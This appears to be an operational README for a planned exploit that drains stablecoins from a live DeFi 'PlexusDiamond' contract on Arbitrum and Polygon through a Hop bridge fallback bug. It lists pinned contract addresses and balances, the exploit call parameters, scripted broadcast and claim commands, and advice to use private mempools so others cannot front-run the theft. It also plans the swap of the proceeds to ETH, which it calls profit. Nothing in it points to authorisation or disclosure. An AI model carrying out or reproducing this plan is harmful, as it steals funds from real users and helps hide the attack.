# EX-228 — PLEXUS — PlexusDiamond Hop fallback drain (Arbitrum + Polygon)

**Verdict: GO / `maturity_gated`** (expected net **$8.90** at current state; min capital **$6.80**; gap lock **6.45 days** for Arbitrum Outbox claim; Polygon claim ~18 min after checkpoint).
**Binding blocker fixed vs dossier:** the dossier's `CBridgeFacet` path is **disabled live** (cBridge governance set `minSend[USDT]=max_uint256` / `maxSend[USDT]=1` on BSC/Arbitrum; fresh fork reverts `amount too small`). The same diamond's `HopFacet.swapAndBridgeToHop` uses the same vulnerable `LibPlexusUtil._tokenDepositAndSwap` balance-delta fallback and is live on Arbitrum and Polygon.

## Addresses (pinned)
| Chain | Diamond | Token drained | Hop bridge / proxy | L1 claim contracts |
|---|---|---|---|---|
| Arbitrum (42161, pin 537905473) | `0x959AD92eaDD9e166FC98F504524458B9b68e9090` | USDT `0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9` (5.924101) | L2 bridge `0x72209Fe68386b37A40d6bCA04f78356fd342491f` (AmmWrapper `0xCB0a4177E0A60247C0Ad18Be87f8eDfF6DD30283`) | Outbox `0x0b9857ae2d4a3dbe74ffe1d7df045bb7f96e4840`; Rollup `0x4dceb440657f21083db8add07665f8ddbe1dcfc0`; L1 USDT bridge `0x3E4a3a4796d16c0Cd582C382691998f7c06420B6` |
| Polygon (137, pin 99925206) | `0xE5F17F9dFb6d229619C9B36df5eFE38C439bA509` | USDT `0xc2132D05D31c914a87C6611C10748AEb04B58e8F` (2.242288) | bridge `0x6c9a1ACF73bd85463A46B0AFc076FBdf602b690B`; proxy `0x73c657d54e8512e59c691ea38a3fa17a5e838c4c` | wrapper `0x1cd391bd1d915d189de162f0f1963c07e60e4cd6`; L1 USDT bridge `0x3E4a3a4796d16c0Cd582C382691998f7c06420B6` |
| Polygon (137, pin 99925206) | same diamond | USDC.e `0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174` (3.609353) | bridge `0x25D8039bB044dC227f741a9e381CA4cEAE2E6aE8`; proxy `0xf8024972590cad31c47c41371ff5c98956311747` | wrapper `0x1e1607db33d38715544e595a5d8f94557c487dfa`; L1 USDC bridge `0x3666f603cc164936c1b87e207f36beba4ac5f18a` |

All exploit calls use `swap.srcToken = 0xEeee...EeEe`, `amount=0`, `swap.swapRouter=1inch v5 0x1111111254EEB25477B68fb85Ed929f73A960582`, `callData=owner() 0x8da5cb5b`, `dstToken=<token>`, so the fallback returns the diamond's full token balance. `hDesc.dstChainId=1`, `recipient=caller`, `bonderFee=5000` raw, `dstAmountOutMin=0`, `dstDeadline=0`.
Explorer links: https://arbiscan.io/address/0x959AD92eaDD9e166FC98F504524458B9b68e9090 , https://polygonscan.com/address/0xE5F17F9dFb6d229619C9B36df5eFE38C439bA509 , https://etherscan.io/address/0x3E4a3a4796d16c0Cd582C382691998f7c06420B6 .

## Files
- `script/PlexusActions.s.sol` — Foundry broadcast script (`ACTION` env; reads `PRIVATE_KEY` from env inside `vm.startBroadcast`, never prints it). Actions: `exploit_arb`, `exploit_poly_usdt`, `exploit_poly_usdc`, `commit_arb`, `commit_poly_usdt`, `commit_poly_usdc`, `outbox_arb`, `receive_poly_usdt`, `receive_poly_usdc`, `withdraw_usdt`, `withdraw_usdc`.
- `test/PlexusHopFork.t.sol` — fork proofs at exact pins (6 passing tests; no signing/broadcast); also negative controls for cBridge-disabled and Stargate-dead.
- `claim.py` — read-only plan by default; `--send` signs locally with `PRIVATE_KEY` from env and submits; parses `TransferSent`, computes single-leaf Hop root (`rootHash = transferId`), builds Arbitrum Outbox proof via NodeInterface `0x...00C8`, fetches Polygon Fx exit-payload from the public proof generator, executes Outbox/wrapper and L1 `withdraw`; optional `swap` command swaps full USDT/USDC to WETH via Uniswap V3 fee-100 and unwraps.
- `run.sh` / `submit.sh` — guarded wrapper; default `--dry-run` runs fork tests **without keys**; broadcast requires `CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX228` plus env key/RPC.
- `unsigned_txs.json` — unsigned audit templates (no signatures/keys).
- `foundry.toml` — local Foundry config.

## Env vars (names only; never put values/keys in files)
Required for dry-run: none (public defaults in test file; optionally `ARB_RPC`, `POLY_RPC`, `BSC_RPC`).
Required for broadcast: `CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX228`, `PRIVATE_KEY`, `ARB_RPC`, `POLY_RPC`, `ETH_RPC`; optional private submission RPCs: `ARB_PRIVATE_RPC_URL`, `POLY_PRIVATE_RPC_URL`, `L1_PRIVATE_RPC_URL`; optional `CLAIM_WAIT` (seconds for Polygon checkpoint polling); optional tx-hash env for `--claim`: `ARB_EXPLOIT_TX`, `ARB_COMMIT_TX`, `POLY_USDT_EXPLOIT_TX`, `POLY_USDT_COMMIT_TX`, `POLY_USDC_EXPLOIT_TX`, `POLY_USDC_COMMIT_TX`.

## Commands
```bash
cd execution-campaign/reports/EX-228-plexus-cbridge-fallback-drain/broadcast
./run.sh --dry-run                 # 6 fork proofs, no key, no broadcast
# 1) Source exploits (three txs) + commits (three txs), from your own shell with env set:
export CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX228
export PRIVATE_KEY="<your key from env/secret store>"   # do not paste into files
export ARB_RPC="<Arbitrum read RPC>"; export POLY_RPC="<Polygon read RPC>"; export ETH_RPC="<Ethereum read RPC>"
export ARB_PRIVATE_RPC_URL="<private Arb RPC>"; export POLY_PRIVATE_RPC_URL="<Polygon Private Mempool/bloXroute>"; export L1_PRIVATE_RPC_URL="<private ETH RPC>"
./run.sh --broadcast --stage source
# copy the 3 exploit tx hashes from output; then commit:
./run.sh --broadcast --stage commit
# copy the 3 commit tx hashes; Polygon claims can be done after checkpoint (~20-60 min):
export POLY_USDT_EXPLOIT_TX=0x... POLY_USDT_COMMIT_TX=0x...
export POLY_USDC_EXPLOIT_TX=0x... POLY_USDC_COMMIT_TX=0x...
python3 claim.py claim --chain polygon --token USDT --exploit-tx "$POLY_USDT_EXPLOIT_TX" --commit-tx "$POLY_USDT_COMMIT_TX" --send --wait 14400
python3 claim.py claim --chain polygon --token USDC --exploit-tx "$POLY_USDC_EXPLOIT_TX" --commit-tx "$POLY_USDC_COMMIT_TX" --send --wait 14400
# Arbitrum: earliest ~6.45 days after commit (L1 outbox challenge period 45818 blocks):
export ARB_EXPLOIT_TX=0x... ARB_COMMIT_TX=0x...
python3 claim.py claim --chain arb --token USDT --exploit-tx "$ARB_EXPLOIT_TX" --commit-tx "$ARB_COMMIT_TX" --send
# Exit stablecoins to ETH treasury (optional; profit already L1 USDT/USDC):
python3 claim.py swap --token USDT --send --unwrap
python3 claim.py swap --token USDC --send --unwrap
```
Expected dry-run: 6/6 tests PASS; logs:
`arb_usdt_before 5924101`, `arb_usdt_after 0`, `arb_pending_after_send 5947809`;
`poly_usdt_before 2242288`, `after 0`, `pending 2243236`;
`poly_usdc_before 3609353`, `after 0`, `pending 3611315`;
`cbridge_ok 0` with `amount too small`; `bsc_stargate_totalWeight 0`.

## Preflight and abort conditions
- Require chain id 42161/137/1, diamond codehash/hash unchanged, diamond USDT/USDC.e exact pinned balances (`5924101`/`2242288`/`3609353` raw), `allowedDex[1inch]=true` (verified by fork test), and `hopBridge`/router mappings present.
- Require `pendingAmountForChainId(1)==0` on the relevant source bridge immediately before exploit+commit (pins confirmed 0; ensures single-leaf root=transferId). If nonzero, wait for next commit/root cycle or extend proof builder; abort.
- Require source bridge `activeChainIds[1]==true`; Arb `lastCommitTimeForChainId(1)+minimumForceCommitDelay(14400) < now` or caller bonder (preflight; current lastCommit 1797227446 so immediate); Polygon `minimumForceCommitDelay()=0`.
- Require L1 wrapper/bridge not paused; Outbox `roots(sendRoot)!=0` and NodeInterface proof root equals confirmed `sendRoot` before Outbox execution; `processedExits` false for Polygon payload.
- Require recipient key/EOA address equals transfer recipient; abort if zero/last-minute slippage unsafe (swap minReturn in `claim.py` is 0 only for tiny size; set minReturn if desired).
- Do not send `commitTransfers` on Polygon from a contract wallet (proxy requires `msg.sender==tx.origin`); use EOA.

## Private mempool / ordering
- **Arbitrum:** no official private mempool; the sequencer orders first-come-first-served. Use bloXroute `arbitrum_private_tx` via an account API endpoint (set `ARB_PRIVATE_RPC_URL`) or Merkle/Blocknative private route; never submit the source exploit to a public RPC. Commit is permissionless and value-free to front-run; can use public RPC. Copycat can replay the same public exploit if visible: mitigation private submission + immediate single-shot; worst case competitor drains diamond and your loss is gas (~$0.05).
- **Polygon:** use Polygon Private Mempool endpoint (elect block producer) or bloXroute `polygon_private_tx` via `POLY_PRIVATE_RPC_URL`; never public mempool for exploit tx. Commit must be from EOA; private mempool also okay.
- **Ethereum L1:** submit Outbox/withdraw with Flashbots Protect (`RPC_URL` flashbots) or MEV Blocker/private bundle (`L1_PRIVATE_RPC_URL`); withdrawals transfer to fixed recipient, so front-running cannot steal funds; copycat can only waste your gas if you leak payload? no.

## Cross-chain funding / repatriation
- Profit asset is canonical USDT/USDC on Ethereum L1 after withdraw: no bridge needed for profit. Swap on Uniswap V3 fee-100 pools `USDT/WETH 0xc7bbec68d12a0d1830360f8ec58fa599ba1b0e9b` and `USDC/WETH 0xe0554a476a092703abdb3ef35c80e0d76d32939f` then unwrap WETH; fee 0.01% + ~150k gas/swap.
- Gas funding: **Relay** native ETH 1->42161 delivers native ETH (live 0.001 ETH -> 0.000986179 ETH, fee+gas ~$0.132) and 1->137 delivers native POL (live 0.001 ETH -> 27.9105 POL, fee+gas ~$0.150); fallback Across SpokePool 1->42161/137 for WETH (live min 0.000317 ETH, fee ~$0.006-0.004, fill ~2s), then unwrap/swap (requires small gas token already); canonical Arbitrum Inbox/Polygon PoS bridge; CEX fallback (KYC/fees).
- Repatriation of residual gas tokens: spend on gas or swap/bridge residual only if > bridge minimum; Relay/Across fee alone exceeds tiny residue, so do not bridge dust back.

## Rollback / failure plan
- Source exploit tx reverts: no state change; retry after preflight; loss gas only.
- Exploit lands but commit reverts: pending transfer remains; call commit again from any EOA once condition passes; funds claimable after root.
- Commit includes another user's pending transfer: root is multi-leaf; do not use single-leaf withdraw; wait for next cycle (next pending set) or use full Merkle proof from all TransferSent events.
- Outbox/wrapper tx reverts: no withdrawal; re-check assertion/proof or proof API; retry; tokens remain in Hop L1 bridge accounting.
- L1 withdraw reverts: root not set or transfer params wrong; check `transferRootCommittedAt(1, transferId)` / root log; retry; never send tokens back to source bridge.
